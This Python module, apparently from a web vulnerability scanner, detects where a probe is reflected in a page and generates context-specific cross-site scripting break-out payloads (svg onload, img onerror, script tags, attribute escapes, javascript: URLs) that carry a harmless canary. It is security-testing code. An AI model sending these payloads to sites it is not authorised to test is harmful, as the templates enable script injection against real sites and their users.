"""
    Context-aware XSS payload selection.

    A reflected value lands somewhere specific: in HTML text, inside a quoted
    attribute, inside a <script> string, in an href, etc. A payload that breaks
    out of one context is dead weight in another. This module looks at where a
    harmless probe was reflected, works out the context(s), and produces a small
    set of break-out payloads tailored to each, with the detection token already
    embedded in an executable position (so the existing detector confirms them).

    It is a front-loaded shortlist, not a replacement for the wordlist: the
    tailored payloads are tried first, the wordlist still follows.
"""
import re
from collections.abc import Callable, Iterable
from typing import Any
from urllib.parse import quote

from ..core.utility import get_cfg
from ..runtime.throttle import SEND_ERRORS

# Context tokens
HTML_TEXT = "html_text"
ATTR_DOUBLE = "attr_double"
ATTR_SINGLE = "attr_single"
ATTR_UNQUOTED = "attr_unquoted"
SCRIPT_STRING_DOUBLE = "script_string_double"
SCRIPT_STRING_SINGLE = "script_string_single"
SCRIPT_BLOCK = "script_block"
COMMENT = "comment"
HREF_JS = "href_js"


def _in_script(before: str) -> bool:
    """True if the last <script> before the marker is still open."""
    opens = [m.end() for m in re.finditer(r"(?i)<script\b[^>]*>", before)]
    closes = [m.end() for m in re.finditer(r"(?i)</script\s*>", before)]
    last_open = opens[-1] if opens else -1
    last_close = closes[-1] if closes else -1
    return last_open > last_close


def _in_comment(before: str) -> bool:
    return before.rfind("<!--") > before.rfind("-->")


def _attr_quote(before: str) -> str:
    """
        Looking back from the marker inside a tag, is the value double-quoted,
        single-quoted or unquoted? Returns '"', "'" or ''.
    """
    # the attribute assignment just before the marker, e.g. foo=" ... MARKER
    m = re.search(r"=\s*(\"|')[^\"']*$", before)
    if m:
        return m.group(1)
    # value="...": an unclosed quote earlier on the tag
    return ""


def _classify(before: str, after: str) -> str:
    if _in_comment(before):
        return COMMENT
    if _in_script(before):
        # inside a <script> block: quoted string or raw code?
        tail = before.rsplit("<script", 1)[-1]
        dq = tail.count('"') % 2 == 1
        sq = tail.count("'") % 2 == 1
        if dq:
            return SCRIPT_STRING_DOUBLE
        if sq:
            return SCRIPT_STRING_SINGLE
        return SCRIPT_BLOCK
    # inside a tag? the last '<' is unclosed
    if before.rfind("<") > before.rfind(">"):
        q = _attr_quote(before)
        # href/src="javascript:...MARKER" -> a JS-url context
        tag_part = before[before.rfind("<"):]
        if re.search(r"(?i)\b(href|src)\s*=\s*['\"]?\s*javascript:", tag_part):
            return HREF_JS
        if q == '"':
            return ATTR_DOUBLE
        if q == "'":
            return ATTR_SINGLE
        return ATTR_UNQUOTED
    return HTML_TEXT


def detect_contexts(html: str, marker: str) -> set[str]:
    """
        The set of contexts in which `marker` appears in `html`. Empty if the
        marker is not found (not reflected).
    """
    contexts = set()
    for m in re.finditer(re.escape(marker), html):
        i = m.start()
        before = html[max(0, i - 600):i]
        after = html[i + len(marker): i + len(marker) + 200]
        contexts.add(_classify(before, after))
    return contexts


def _js(token: str) -> str:
    """The executable fragment carrying the token (single-quoted inside)."""
    return "window.__XSS_CANARY__='%s'" % token


def _breakouts(context: str, token: str) -> list[str]:
    j = _js(token)
    # Event handlers are double-quoted so the detector's on<handler>="...token..."
    # rule confirms them.
    svg = '<svg onload="%s">' % j
    img = '<img src=x onerror="%s">' % j
    return {
        HTML_TEXT: [svg, img, "<script>%s</script>" % j],
        ATTR_DOUBLE: ['">%s' % svg, '" onmouseover="%s" x="' % j],
        ATTR_SINGLE: ["'>%s" % svg, "' onmouseover=\"%s\" x='" % j],
        ATTR_UNQUOTED: ['>%s' % svg, ' onmouseover="%s" ' % j],
        SCRIPT_STRING_DOUBLE: ['";%s;//' % j, '</script>%s' % svg],
        SCRIPT_STRING_SINGLE: ["';%s;//" % j, '</script>%s' % svg],
        SCRIPT_BLOCK: ['%s;//' % j, '</script>%s' % svg],
        COMMENT: ['-->%s' % svg],
        HREF_JS: ['javascript:%s' % j],
    }.get(context, [])


def context_payloads(contexts: Iterable[str], token: str) -> list[tuple[str, str]]:
    """
        Break-out payloads for the detected contexts as (label, marked) pairs,
        the token already embedded. De-duplicated, order preserved.
    """
    out = []
    seen = set()
    chain = _tamper_chain()
    for ctx in sorted(contexts):
        for marked in _breakouts(ctx, token):
            if chain:
                # --tamper applies to every payload sent, these included
                from ..mutators import apply_chain
                marked = apply_chain(marked, chain)
            if marked in seen:
                continue
            seen.add(marked)
            out.append(("ctx:%s" % ctx, marked))
    return out


def _tamper_chain() -> list[str]:
    return list((get_cfg().get("mutate") or {}).get("tamper") or [])


def prebuilt_context_payloads(html: str, marker: str, token: str) -> list[tuple[str, str, str]]:
    """
        Convenience for the fuzzers: detect contexts in `html` (where `marker`
        was reflected) and return (label, marked, url_encoded) tuples ready to
        prepend to a prebuilt payload list. Empty if nothing reflected.
    """
    contexts = detect_contexts(html, marker)
    return [(label, marked, quote(marked, safe="")) for label, marked in context_payloads(contexts, token)]


def context_payloads_via_probe(send: Callable[..., Any], token: str, probe: str | None = None) -> list[str]:
    """
        Send a harmless probe through `send(value) -> response`, find where it
        is reflected, and return the context-tailored break-out payloads as
        marked strings (the detection token already embedded in an executable
        position). Empty if the probe is not reflected or the request fails.

        This gives the JSON-leaf / header / cookie transports the same
        context-aware payloads the query/form path already builds, so a value
        reflected into a quoted attribute or a script string is broken out of
        (and made detectable) rather than only tried with the raw wordlist.
    """
    probe = probe or ("xssprobe-%s" % token)
    try:
        resp = send(probe)
    except SEND_ERRORS:
        return []
    body = getattr(resp, "text", "") if resp is not None else ""
    if not body:
        return []
    return [marked for _label, marked, _enc in prebuilt_context_payloads(body, probe, token)]
